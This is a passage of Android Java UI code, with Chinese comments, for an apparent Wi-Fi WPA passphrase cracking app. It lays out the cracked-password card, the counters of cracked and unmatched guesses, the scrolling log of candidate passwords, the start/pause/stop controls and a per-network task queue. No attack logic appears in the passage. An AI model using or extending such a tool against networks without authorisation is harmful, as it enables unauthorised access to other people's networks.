            android.content.ClipboardManager cm = (android.content.ClipboardManager)
                    getSystemService(CLIPBOARD_SERVICE);
            if (cm != null) {
                cm.setPrimaryClip(android.content.ClipData.newPlainText("WPAForge", pw));
                Toast.makeText(this, L.s("口令已复制", "Passphrase copied"),
                        Toast.LENGTH_SHORT).show();
            }
        });
        hitTop.addView(hitCopy);
        hitCard.addView(hitTop);
        hitCard.setTag(hitTitle);      // 标题文字在命中时才填（带 SSID）

        hitPw = new TextView(this);
        hitPw.setTextSize(AmberTheme.FS_DISPLAY);
        hitPw.setTextColor(TEXT);
        hitPw.setTypeface(Typeface.MONOSPACE);
        hitPw.setPadding(0, px(6), 0, px(2));
        hitPw.setTextIsSelectable(true);
        hitCard.addView(hitPw);

        hitMeta = new TextView(this);
        hitMeta.setTextSize(AmberTheme.FS_SMALL);
        hitMeta.setTextColor(TEXT_DIM);
        hitCard.addView(hitMeta);

        pageConnect.addView(hitCard, cardLp(AmberTheme.GAP_CARD));

        // ================= ④b 结算卡（跑完之后的结论）=================
        resultCard = AmberTheme.card(this, dp, R);
        resultCard.setVisibility(View.GONE);

        resultTitle = new TextView(this);
        resultTitle.setTextSize(AmberTheme.FS_STATE);
        resultTitle.setTextColor(TEXT);
        resultTitle.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        resultCard.addView(resultTitle);

        resultSub = new TextView(this);
        resultSub.setTextSize(AmberTheme.FS_BODY);
        resultSub.setTextColor(TEXT_DIM);
        LinearLayout.LayoutParams rslp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rslp.topMargin = px(4);
        resultCard.addView(resultSub, rslp);

        resultWhy = new TextView(this);
        resultWhy.setTextSize(AmberTheme.FS_BODY);
        resultWhy.setTextColor(AmberTheme.TEXT_DIM);
        resultWhy.setLineSpacing(px(4), 1f);
        LinearLayout.LayoutParams rwlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rwlp.topMargin = px(10);
        resultCard.addView(resultWhy, rwlp);

        resultActions = new LinearLayout(this);
        resultActions.setOrientation(LinearLayout.HORIZONTAL);
        resultActions.setPadding(0, px(12), 0, 0);
        resultCard.addView(resultActions);
        pageConnect.addView(resultCard, cardLp(AmberTheme.GAP_CARD));

        // ================= ④ 任务进度卡 =================
        progressCard = AmberTheme.card(this, dp, R);

        LinearLayout progTop = new LinearLayout(this);
        progTop.setOrientation(LinearLayout.HORIZONTAL);
        // 1.9.68：状态行与右侧百分比必须**垂直居中对齐**。
        // 原来用 BOTTOM，图标贴着底部、文字基线也在底部，
        // 22sp 图标与 30sp 百分比在视觉上就错开了。
        progTop.setGravity(Gravity.CENTER_VERTICAL);

        // 1.9.68：主状态行 = **同一套布局**的「图标 + 文字」组件。
        // 图标用 Canvas 自绘（不用 Unicode 字符），与文字同高度、同色、
        // 同基线；所有状态只换图标/文字/色，结构不动。
        stateIconView = new ImageView(this);
        stateIconView.setScaleType(ImageView.ScaleType.FIT_CENTER);
        stateIconView.setBackground(null);
        LinearLayout stateRow = new LinearLayout(this);
        stateRow.setOrientation(LinearLayout.HORIZONTAL);
        stateRow.setGravity(Gravity.CENTER_VERTICAL);
        stateRow.setBaselineAligned(false);
        stateRow.addView(stateIconView, stateIconParams(dp));
        stateBig = new TextView(this);
        // 与 30sp 百分比同一行：文字取 FS_STAT(19sp) 偏上一档，视觉上主次分明，
        // 又能让「图标+文字」与右侧数字在一条水平线上（不再顶部留空）。
        stateBig.setTextSize(AmberTheme.FS_DISPLAY);
        stateBig.setTextColor(AmberTheme.TEXT_DIM);
        stateBig.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        stateRow.addView(stateBig, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        /*
         * 状态行**允许折两行**（2026-11-02 收口）。
         *
         * 原来 setSingleLine(true) + ellipsize=END：字体放大到 1.3× 时，
         * 「‖ 已暂停 · 进度已保留」这种长状态会被截成「‖ 已暂停 · 进度…」——
         * 偏巧截掉的正是「进度已保留」这句用户最需要看到的。
         * 现在最多两行，宁可占一行高度也不丢信息。
         */
        stateBig.setSingleLine(false);
        stateBig.setMaxLines(2);
        stateBig.setEllipsize(null);
        // 行高由最高元素（30sp 百分比）决定；stateRow 必须**撑满行高**，
        // 否则 22sp 文字居中后上下会各留一截空白（真机截图里的「顶部空缺」）。
        progTop.addView(stateRow, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.MATCH_PARENT, 1f));

        statPctView = new TextView(this);
        statPctView.setTextSize(AmberTheme.FS_HERO);
        statPctView.setTextColor(ACCENT);
        statPctView.setTypeface(Typeface.MONOSPACE);
        statPctView.setText("—");                 // 未就绪时是「—」，不编一个 0.0%
        statPctView.setTextColor(AmberTheme.TEXT_FAINT);   // 未知态弱色，有数才转琥珀
        progTop.addView(statPctView);
        progressCard.addView(progTop);

        // **阶段说明行**（2026-11-21 UI 专项）。
        //
        // 改造前：空闲态只有「空闲 · 未开始」一行，下面统计被 GONE，
        // 整张卡大片空白，用户看不出「下一步该干什么」。
        //
        // 现在补一行说明，内容由 CrackPhaseView.hint 提供 ——
        // 它只描述**已有事实**（例如「选好目标和字典后即可开始」），
        // 不预测、不伪造状态。
        phaseHintView = new TextView(this);
        phaseHintView.setTextSize(AmberTheme.FS_LABEL);
        phaseHintView.setTextColor(AmberTheme.TEXT_FAINT);
        phaseHintView.setLineSpacing(px(3), 1f);
        phaseHintView.setPadding(0, px(4), 0, 0);
        progressCard.addView(phaseHintView);

        countsLineView = new TextView(this);
        countsLineView.setTextSize(AmberTheme.FS_BODY);
        countsLineView.setTextColor(AmberTheme.TEXT_DIM);
        countsLineView.setSingleLine(false);
        countsLineView.setText(L.s("已执行 —  /  总数 —", "tried —  /  total —"));
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.topMargin = px(8);
        progressCard.addView(countsLineView, clp);

        LinearLayout statRow = new LinearLayout(this);
        statRowView = statRow;
        statRow.setOrientation(LinearLayout.VERTICAL);
        statHitView = AmberTheme.stat(this);
        statWrongView = AmberTheme.stat(this);
        statMissView = AmberTheme.stat(this);
        statEnvView = AmberTheme.stat(this);
        statHitView.setText("—"); statWrongView.setText("—");
        statMissView.setText("—"); statEnvView.setText("—");
        statHitView.setTextColor(AmberTheme.TEXT_FAINT);
        statWrongView.setTextColor(AmberTheme.TEXT_FAINT);
        statMissView.setTextColor(AmberTheme.TEXT_FAINT);
        statEnvView.setTextColor(AmberTheme.TEXT_FAINT);
        // 三格固定一行（不再按宽度拆 2 列）：2+1 断行会让「环境异常」单独占半行，
        // 视觉上像缺一块（用户截图里的失衡感）。
        final int statCols = 3;
        java.util.List<LinearLayout> statCells = new java.util.ArrayList<>();
        // 1.9.69 用户口径：只留三项 —— 破解成功 / 未命中 / 环境异常（一行三格）。
        // 「已证实错误」并入「未命中」（对用户同义：这条密码不对），
        // 技术上仍单独计数（TriedSet/已排除），只是不再上主屏。
        statCells.add(AmberTheme.statColumn(this, dp,
                L.s("破解成功", "CRACKED"), statHitView));
        statCells.add(AmberTheme.statColumn(this, dp,
                L.s("未命中", "NO MATCH"), statWrongView));
        statCells.add(AmberTheme.statColumn(this, dp,
                L.s("环境异常", "ENV ERROR"), statEnvView));
        LinearLayout curStatRow = null;
        for (int ci = 0; ci < statCells.size(); ci++) {
            if (ci % statCols == 0) {
                curStatRow = new LinearLayout(this);
                curStatRow.setOrientation(LinearLayout.HORIZONTAL);
                LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                        ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
                if (ci > 0) rlp.topMargin = px(14);
                statRow.addView(curStatRow, rlp);
            }
            // 1.9.69：每格必须**占满**自己的份额（MATCH_PARENT + weight=1），
            // 否则内容宽度只有 WRAP_CONTENT，右侧会留一大块空白（用户截图圈出的地方）。
            LinearLayout cell = statCells.get(ci);
            cell.setLayoutParams(new LinearLayout.LayoutParams(
                    0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
            curStatRow.addView(cell);
        }
        LinearLayout.LayoutParams srlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        srlp.topMargin = px(12);
        progressCard.addView(statRow, srlp);

        statSumView = new TextView(this);
        statSumView.setTextSize(AmberTheme.FS_SMALL);
        statSumView.setTextColor(AmberTheme.TEXT_FAINT);
        statSumView.setSingleLine(false);
        statSumView.setVisibility(View.GONE);
        LinearLayout.LayoutParams smlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        smlp.topMargin = px(8);
        progressCard.addView(statSumView, smlp);

        breakdownView = new TextView(this);
        breakdownView.setTextSize(AmberTheme.FS_SMALL);
        breakdownView.setTextColor(AmberTheme.TEXT_DIM);
        breakdownView.setSingleLine(false);
        breakdownView.setLineSpacing(px(3), 1f);
        breakdownView.setVisibility(View.GONE);
        LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        blp.topMargin = px(10);
        progressCard.addView(breakdownView, blp);

        // 进度条沿用既有 StagedProgress（分层 / 流光 / 动画都在它里面），
        // 只把配色接到主题上，避免「页面主色」与「进度条主色」各写一个值。
        connectProgress = new io.github.wlmosv_png.wpaforge.ui.StagedProgress(this);
        connectProgress.setPalette(ACCENT, AmberTheme.ACCENT_DIM, AmberTheme.ACCENT_MID,
                TEXT, AmberTheme.TEXT_DIM, AmberTheme.CARD_2,
                OK_GREEN, AmberTheme.OK_DIM, AmberTheme.OK_MID);
        LinearLayout.LayoutParams plp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        plp.topMargin = px(14);
        connectProgress.setVisibility(View.GONE);
        progressCard.addView(connectProgress, plp);

        LinearLayout footRow = new LinearLayout(this);
        footRowView = footRow;
        footRow.setOrientation(LinearLayout.HORIZONTAL);
        statRateView = new TextView(this);
        statRateView.setTextSize(AmberTheme.FS_BODY);
        statRateView.setTextColor(AmberTheme.TEXT_DIM);
        statEtaView = new TextView(this);
        statEtaView.setTextSize(AmberTheme.FS_BODY);
        statEtaView.setTextColor(AmberTheme.TEXT_DIM);
        statEtaView.setGravity(Gravity.END);
        statRateView.setText(L.s("速率 待测", "rate —"));
        statEtaView.setText(L.s("剩余 待估", "ETA —"));
        footRow.addView(statRateView, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        footRow.addView(statEtaView, new LinearLayout.LayoutParams(
                0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
        LinearLayout.LayoutParams frlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        frlp.topMargin = px(10);
        progressCard.addView(footRow, frlp);

        // ── 多字典计划 / 本次跳过 ────────────────────────────────────────
        // 「跳过」必须拆成「已证实错误」与「没跑出结果」两半显示：
        // 只写「跳过 120 条」，用户没法判断里面有没有可能包含正确密码。
        planLineView = new TextView(this);
        planLineView.setTextSize(AmberTheme.FS_SMALL);
        planLineView.setTextColor(AmberTheme.TEXT_DIM);
        planLineView.setVisibility(View.GONE);
        LinearLayout.LayoutParams pllp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        pllp.topMargin = px(8);
        progressCard.addView(planLineView, pllp);

        runMetaView = new TextView(this);
        runMetaView.setTextSize(AmberTheme.FS_SMALL);
        runMetaView.setTextColor(AmberTheme.TEXT_FAINT);
        runMetaView.setSingleLine(false);
        // 1.9.68：参数块整体靠右，与左上角的计划行形成左右分列，不再堆在左侧。
        runMetaView.setGravity(Gravity.END);
        runMetaView.setVisibility(View.GONE);
        LinearLayout.LayoutParams rmlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        rmlp.topMargin = px(4);
        progressCard.addView(runMetaView, rmlp);

        finishNote = new TextView(this);
        finishNote.setTextSize(AmberTheme.FS_SMALL);
        finishNote.setTextColor(ACCENT);
        finishNote.setLineSpacing(px(3), 1f);
        finishNote.setVisibility(View.GONE);
        LinearLayout.LayoutParams fnlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        fnlp.topMargin = px(10);
        progressCard.addView(finishNote, fnlp);

        pageConnect.addView(progressCard, cardLp(AmberTheme.GAP_CARD));

        // ================= ⑤ 状态与事件卡 =================
        eventCard = AmberTheme.card(this, dp, R);

        // 当前处理项（等宽大字 + 上两条）
        // 词汇改过：原来叫「当前候选」—— 跑完之后它还挂在那儿，
        // 会让用户以为"还在跑"。现在分两个词：
        //   运行中 = 正在尝试（主动语态）
        //   结束后 = 最后尝试（陈述事实，且**不说"完成"**——没找到不算完成）
        candLabel = AmberTheme.label(this, L.s("正在尝试", "TRYING"));
        candRoll = new io.github.wlmosv_png.wpaforge.ui.CandidateRoll(this);
        // 1.9.68：候选区统一节奏 —— 标签 → 大字 6dp，大字 → 上两条 8dp。
        // 原来大字是 FrameLayout + WRAP_CONTENT，行高随字体浮动，
        // 与下方「上两条」之间会忽大忽小（真机截图里大字下面贴着两条小字）。
        LinearLayout.LayoutParams candLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        candLp.topMargin = px(6);
        candRoll.setLayoutParams(candLp);
        candPrev = new TextView(this);
        candPrev.setTextSize(AmberTheme.FS_SMALL);
        candPrev.setTextColor(AmberTheme.TEXT_FAINT);
        candPrev.setTypeface(Typeface.MONOSPACE);
        candPrev.setLineSpacing(px(4), 1f);
        candPrev.setPadding(0, px(8), 0, 0);
        candPrev.setVisibility(View.GONE);
        candBox = new LinearLayout(this);
        candBox.setOrientation(LinearLayout.VERTICAL);
        candBox.setVisibility(View.GONE);
        candBox.addView(candLabel);
        candBox.addView(candRoll);
        candBox.addView(candPrev);
        eventCard.addView(candBox, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        // 攻击流工具条：折叠 / 级别筛选 / 清空（语义与回调不变）
        flowHeader = new LinearLayout(this);
        flowHeader.setOrientation(LinearLayout.HORIZONTAL);
        flowHeader.setGravity(Gravity.CENTER_VERTICAL);
        flowHeader.setPadding(0, px(12), 0, px(6));

        /*
         * 展开/收起指示（2026-11-02 第二次重绘）。
         *
         * 演变：11.5sp 裸三角（太小、看不出可点）-> 32dp 黄色圆钮（太大、太抢眼）
         * -> 现在这样：三角形保留，但用**触摸区**而不是**视觉块**来保证可点。
         *
         * 用户要的是「一个三角形」，不是一颗按钮。所以：
         *   · 视觉：只有一个 15sp 的实心三角，无背景、无描边；
         *   · 触控：左右 10dp 内边距撑到 ~46dp 宽 —— 拇指能点中，
         *     但屏幕上看到的仍然只是一枚小三角；
         *   · 整行标题依旧可点，双保险。
         */
        // 1.9.68：折叠箭头也改成 Canvas 矢量图标 —— 原来是一枚 15sp 的 Unicode 三角，
        // 比「攻击流」标题小一大截，看起来像临时拼的符号。现在图标画布 20dp，
        // 与标题文字行高一致，点击区靠 padding 撑到 44dp。
        flowChevron = new ImageView(this);
        flowChevron.setScaleType(ImageView.ScaleType.FIT_CENTER);
        flowChevron.setImageDrawable(new io.github.wlmosv_png.wpaforge.ui.StatusIcons(
                io.github.wlmosv_png.wpaforge.ui.StatusIcons.Kind.CHEVRON_RIGHT, ACCENT));
        flowChevron.setBackground(null);
        flowChevron.setClickable(true);
        flowChevron.setFocusable(true);
        flowChevron.setOnClickListener(v -> toggleStream());
        /*
         * 1.9.69：箭头的尺寸/内边距一次说清，不再各调各的。
         *
         *   · 视图 13dp 宽 × 26dp 高（窄高）。箭头是窄高图形，
         *     尺寸由**高度**决定（见 StatusIcons.CHEVRON_RIGHT），
         *     所以宽度只要够放下墨迹，不必再白占 26dp。
         *   · padding 全 0：padding 吃的是**绘制区**。历史上
         *     6/8dp padding 把 22dp 画布挤到实绘 8dp，真机上箭头成了个小逗号。
         *   · 图标把墨迹左缘画在自己的左缘上 → 「视图左缘 == 墨迹左缘」。
         *
         * 三者叠加：箭头墨迹、下方标题、上方「正在尝试 / 候选大字 / 历史候选」
         * 全部落在卡片内容左缘同一条竖线上。
         * 点击区不靠 padding 撑：整行 flowHeader 本来就可点，箭头只是其中一个开关。
         */
        flowChevron.setPadding(0, 0, 0, 0);
        LinearLayout.LayoutParams fcvp = new LinearLayout.LayoutParams(
                Math.round(13 * dp), Math.round(26 * dp));
        fcvp.gravity = Gravity.CENTER_VERTICAL;
        flowHeader.addView(flowChevron, fcvp);

        flowLabel = new TextView(this);
        flowLabel.setTextSize(AmberTheme.FS_SMALL);
        flowLabel.setTextColor(TEXT_DIM);
        flowLabel.setLetterSpacing(0.04f);
        flowLabel.setText(L.s("攻击流", "CANDIDATES"));
        // 1.9.68：标题必须**单行 + 不可压缩**。
        // 原来 weight=1 让它与右侧胶囊抢空间，运行中行数一多就被挤成竖排
        // （「攻/击/流」三行，真机截图复现）。
        flowLabel.setSingleLine(true);
        flowLabel.setEllipsize(TextUtils.TruncateAt.END);
        LinearLayout.LayoutParams flp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        flp.leftMargin = px(6);
        flp.rightMargin = px(6);
        flowHeader.addView(flowLabel, flp);

        flowCount = new TextView(this);
        flowCount.setTextSize(AmberTheme.FS_SMALL);
        flowCount.setTextColor(AmberTheme.TEXT_FAINT);
        flowCount.setSingleLine(true);
        LinearLayout.LayoutParams fcp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        fcp.rightMargin = px(8);
        flowHeader.addView(flowCount, fcp);

        // 弹性空隙：标题/行数靠左成组，四枚胶囊靠右成组。
        // 中间用 0 宽的 weight 占位，任何宽度下都不会把标题挤成竖排。
        View flowSpacer = new View(this);
        flowHeader.addView(flowSpacer, new LinearLayout.LayoutParams(0, 1, 1f));

        chipKey = makeFlowChip(L.s("关键", "Key"), null);
        chipKey.setClickable(true);
        chipKey.setFocusable(true);
        chipKey.setOnClickListener(v -> {
            streamKeyOnly = true;
            styleFlowChips();
            renderStream();
        });
        flowHeader.addView(chipKey);

        chipAll = makeFlowChip(L.s("全部", "All"), null);
        chipAll.setClickable(true);
        chipAll.setFocusable(true);
        chipAll.setOnClickListener(v -> {
            streamKeyOnly = false;
            styleFlowChips();
            renderStream();
        });
        flowHeader.addView(chipAll);

        chipDetail = makeFlowChip(L.s("详情", "Detail"), null);
        chipDetail.setOnClickListener(v -> {
            streamDetailMode = !streamDetailMode;
            styleFlowChips();
            renderStream();
        });
        flowHeader.addView(chipDetail);
        styleFlowChips();

        flowClear = makeFlowChip(L.s("清空", "Clear"), null);
        flowClear.setTextColor(DANGER);
        flowClear.setBackground(roundBg(AmberTheme.DANGER_BG, AmberTheme.RADIUS_CHIP));
        flowClear.setOnClickListener(v -> {
            streamBuffer.clear();          // SpannableStringBuilder 用 clear()
            streamBuffer.clearSpans();     // 一起清掉残留的颜色 span
            streamLines.clear();           // 全量列表也清，否则切「全部」会又冒出来
            if (connectStreamView != null) connectStreamView.setText("");
            updateFlowHeader();
            updateJumpLatest();
            updateEmptyHint();
            applyStreamHeight();           // 清空后收起日志区，不留一大块空白
            Toast.makeText(this, L.s("现场已清空", "Log cleared"),
                    Toast.LENGTH_SHORT).show();
        });
        flowClear.setClickable(true);
        flowClear.setFocusable(true);
        flowHeader.addView(flowClear);

        flowHeader.setOnClickListener(v -> toggleStream());
        eventCard.addView(flowHeader);

        connectStreamView = new TextView(this);
        connectStreamView.setTextSize(AmberTheme.FS_LOG);
        connectStreamView.setTextColor(TEXT_DIM);
        connectStreamView.setTypeface(Typeface.MONOSPACE);
        connectStreamView.setPadding(px(14), px(12), px(14), px(12));
        // 不要开 setTextIsSelectable：
        // 可选模式的 TextView 会把滑动手势吃掉（它要处理文本选择），
        // 表现就是「日志滚不动」。需要复制时用「导出日志」。
        connectStreamView.setTextIsSelectable(false);
        connectStreamView.setLineSpacing(px(4), 1f);
        connectStreamView.setHorizontallyScrolling(false);

        streamScroll = new android.widget.ScrollView(this);
        streamScroll.setBackground(roundBgStatic(SUNKEN, AmberTheme.RADIUS_CARD));
        streamScroll.setFillViewport(true);
        streamScroll.setVerticalScrollBarEnabled(true);
        streamScroll.setScrollBarStyle(android.view.View.SCROLLBARS_INSIDE_INSET);
        streamScroll.setScrollbarFadingEnabled(false);
        streamScroll.setOverScrollMode(android.view.View.OVER_SCROLL_ALWAYS);
        streamScroll.addView(connectStreamView);

        // 手指落在日志区时明确告诉外层「这段手势归我」，否则外层 ScrollView 会截走滑动。
        streamScroll.setOnTouchListener((v, e) -> {
            if (e.getAction() == android.view.MotionEvent.ACTION_DOWN) {
                v.getParent().requestDisallowInterceptTouchEvent(true);
                streamAutoScroll = false;
                updateJumpLatest();
            } else if (e.getAction() == android.view.MotionEvent.ACTION_UP
                    || e.getAction() == android.view.MotionEvent.ACTION_CANCEL) {
                v.getParent().requestDisallowInterceptTouchEvent(false);
                android.view.View child = streamScroll.getChildAt(0);
                if (child != null
                        && streamScroll.getScrollY() + streamScroll.getHeight()
                           >= child.getMeasuredHeight() - px(24)) {
                    streamAutoScroll = true;
                }
                updateJumpLatest();
            }
            return false;
        });

        streamParams = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, px(300));

        // 「回到最新」浮标固定在日志区右下角内侧（不压工具条）。
        android.widget.FrameLayout streamWrap = new android.widget.FrameLayout(this);
        streamWrapView = streamWrap;
        streamWrap.addView(streamScroll, new android.widget.FrameLayout.LayoutParams(
                android.widget.FrameLayout.LayoutParams.MATCH_PARENT,
                android.widget.FrameLayout.LayoutParams.MATCH_PARENT));

        jumpLatestBtn = new TextView(this);
        jumpLatestBtn.setText(L.s("↓ 最新", "↓ Latest"));
        jumpLatestBtn.setTextSize(AmberTheme.FS_SMALL);
        jumpLatestBtn.setTextColor(ON_ACCENT);
        jumpLatestBtn.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        jumpLatestBtn.setPadding(px(12), px(6), px(12), px(6));
        jumpLatestBtn.setBackground(roundBg(ACCENT, AmberTheme.RADIUS_CHIP));
        jumpLatestBtn.setVisibility(View.GONE);
        jumpLatestBtn.setOnClickListener(v -> {
            streamAutoScroll = true;
            if (streamScroll != null) {
                streamScroll.post(() ->
                        streamScroll.fullScroll(android.view.View.FOCUS_DOWN));
            }
            updateJumpLatest();
        });
        android.widget.FrameLayout.LayoutParams jflp =
                new android.widget.FrameLayout.LayoutParams(
                        android.widget.FrameLayout.LayoutParams.WRAP_CONTENT,
                        android.widget.FrameLayout.LayoutParams.WRAP_CONTENT);
        jflp.gravity = Gravity.BOTTOM | Gravity.END;
        jflp.rightMargin = px(12);
        jflp.bottomMargin = px(12);
        streamWrap.addView(jumpLatestBtn, jflp);

        eventCard.addView(streamWrap, streamParams);

        // 空状态引导：与日志区**二选一**显示，不再各占一块。
        connectEmptyHint = new TextView(this);
        connectEmptyHint.setTextSize(AmberTheme.FS_BODY);
        connectEmptyHint.setTextColor(TEXT_DIM);
        connectEmptyHint.setGravity(Gravity.CENTER);
        connectEmptyHint.setPadding(px(16), px(22), px(16), px(22));
        connectEmptyHint.setBackground(roundBgStatic(SUNKEN, AmberTheme.RADIUS_CARD));
        eventCard.addView(connectEmptyHint);
        updateEmptyHint();

        pageConnect.addView(eventCard, cardLp(AmberTheme.GAP_CARD));

        // ================= ⑥ 底部操作卡 =================
        actionsCard = AmberTheme.card(this, dp, R);
        LinearLayout actions = new LinearLayout(this);
        actions.setOrientation(LinearLayout.HORIZONTAL);

        startBtn = primaryAction(L.s("开始破解", "Start"), ACCENT, ON_ACCENT);
        startBtn.setOnClickListener(v -> guardedClick("start", this::startConnect));
        // 1.9.68：三个按钮等宽（原 1.4:1:1 让「开始破解」明显过宽），
        // 主次只靠底色区分，不再靠宽度。
        actions.addView(startBtn, actParamsV(8, 1f));

        pauseBtn = primaryAction(L.s("暂停", "Pause"), AmberTheme.NEUTRAL_BG, TEXT);
        pauseBtn.setOnClickListener(v -> guardedClick("pause", this::onPauseResumeClicked));
        actions.addView(pauseBtn, actParamsV(8, 1f));

        stopBtn = primaryAction(L.s("停止", "Stop"), AmberTheme.DANGER_BG, DANGER);
        stopBtn.setOnClickListener(v -> guardedClick("stop", this::onStopClicked));
        actions.addView(stopBtn, actParamsV(0, 1f));
        actionsCard.addView(actions);

        actionsHint = AmberTheme.label(this, "");
        actionsHint.setTextSize(AmberTheme.FS_SMALL);
        LinearLayout.LayoutParams ahlp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        ahlp.topMargin = px(10);
        actionsCard.addView(actionsHint, ahlp);

        pageConnect.addView(actionsCard, cardLp(AmberTheme.GAP_CARD));

        // 队列（多目标才有意义，空时不占位置）
        queueBox = new LinearLayout(this);
        queueBox.setOrientation(LinearLayout.VERTICAL);
        queueBox.setPadding(0, px(AmberTheme.GAP_CARD), 0, 0);
        pageConnect.addView(queueBox);

        /* 开关与高级设置仍收在弹窗里，主界面不再占位置。
         * 2026-12-03：原本这里把 smartToggle / targetDictToggle 置 null，
         * 但那两个字段连同 update*Toggle() 已一并删除（P1-7 死代码治理）——
         * 它们从来没被赋过非 null 值，置 null 这一步本身也是死的。 */

        // 初始化显示（与改版前同一组调用，顺序一致）
        updateTargetLabel();
        updateConnectDict();
        updateConnectMode();
        renderProgressCardState();
        applyStreamHeight();
        updateFlowHeader();
        refreshQueue();
    }

    /** 卡片在页面里的通用外间距（卡片之间保持一致的视觉间距） */
    private LinearLayout.LayoutParams cardLp(int topMarginDp) {
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        if (topMarginDp > 0) lp.topMargin = px(topMarginDp);
        return lp;
    }

    /** 静态圆角面（卡片内部、日志底）：无可点语义，不加波纹。
     *  1.9.97：深色表面一律磨砂玻璃，亮色保持实心。 */
    private android.graphics.drawable.Drawable roundBgStatic(int color, float radiusDp) {
        if (isLight(color)) {
            return io.github.wlmosv_png.wpaforge.ui.UiKit.round(color, dp(radiusDp));
        }
        return io.github.wlmosv_png.wpaforge.ui.UiKit.glassRound(dp(radiusDp));
    }

    /**
     * 进度卡的「当前状态」大字与底部可用性说明。
     *
     * <p><b>只读现有状态</b>：队列里任务的真实 {@code state} + 服务是否在跑 +
     * 最近一次任务的真实 outcome。这里不新增状态位、不推断「成功/失败」，
     * 也不把「未知」写成「正常」。
     */
    /**
     * **当前队列的聚合状态 —— 唯一的运行状态来源**（U2）。
     *
     * <h3>为什么必须抽出来</h3>
     * 真机实测（2026-11-02）：破解页顶部显示「已暂停 · 进度已保留」，
     * 同一屏的攻击流空状态却写着「准备就绪 · 点下面的「▶ 开始」」——
     * 一个是「有暂停的任务」，一个是「什么都没有」。用户完全不知道该点开始还是继续。
     *
     * <p>根因：两个地方各自推断状态 ——
     * {@code renderProgressCardState()} 看 {@code queueCache} 的任务状态，
     * 空状态提示只看「有没有选目标和字典」。它们不共享任何模型。
     *
     * <p>现在两处都调本方法。
     */
    /**
     * **本目标**的队列状态 —— 全页唯一判据（1.9.115）。
     *
     * <h3>为什么必须按目标</h3>
     * 旧实现（{@code currentQueueState}）和 {@code syncButtons} 都遍历**整个队列**，
     * 于是只要队列里任何位置有一条 PAUSED —— 哪怕属于**另一个 Wi-Fi**、
     * 哪怕是一周前的 —— 当前目标就会：
     * <ul>
     *   <li>「开始破解」永久禁用（用户换了目标、换了字典也点不动）；</li>
     *   <li>日志区显示「已暂停 · 点继续接着跑」，可本目标一条任务都没有；</li>
     *   <li>「继续」可点，但它跑的是**别的网络**的那条。</li>
     * </ul>
     * 真机实测（2026-12-20，队列里 7 条跨 2 个目标）：这就是用户说的
     * 「难道只有停止才管用吗」的另一半 —— 连「开始」都不给点。
     *
     * <p>RUNNING / PENDING 优先于 PAUSED（有任务在动就不算暂停），
     * 只在**同一目标**范围内比较。
     */
    private TaskQueue.State targetQueueState() {
        final String key = currentTargetKey();
        TaskQueue.State paused = null;
        for (TaskQueue.Task t : queueCache) {
            if (t == null) continue;
            if (!key.isEmpty()
                    && !key.equals(io.github.wlmosv_png.wpaforge.audit.TriedSet
                            .targetKey(t.bssid, t.ssid))) continue;
            if (t.state == TaskQueue.State.RUNNING) return TaskQueue.State.RUNNING;
            if (t.state == TaskQueue.State.PENDING) {
                if (paused == null) paused = TaskQueue.State.PENDING;
                continue;
            }
            if (t.state == TaskQueue.State.PAUSED && paused == null) paused = TaskQueue.State.PAUSED;
        }
        return paused;
    }

    /** 兼容旧调用：语义已收敛到「本目标」。 */
    private TaskQueue.State currentQueueState() {
        return targetQueueState();
    }

    /**
     * CrackPhaseView.Tone → 实际颜色（唯一映射点）。
     *
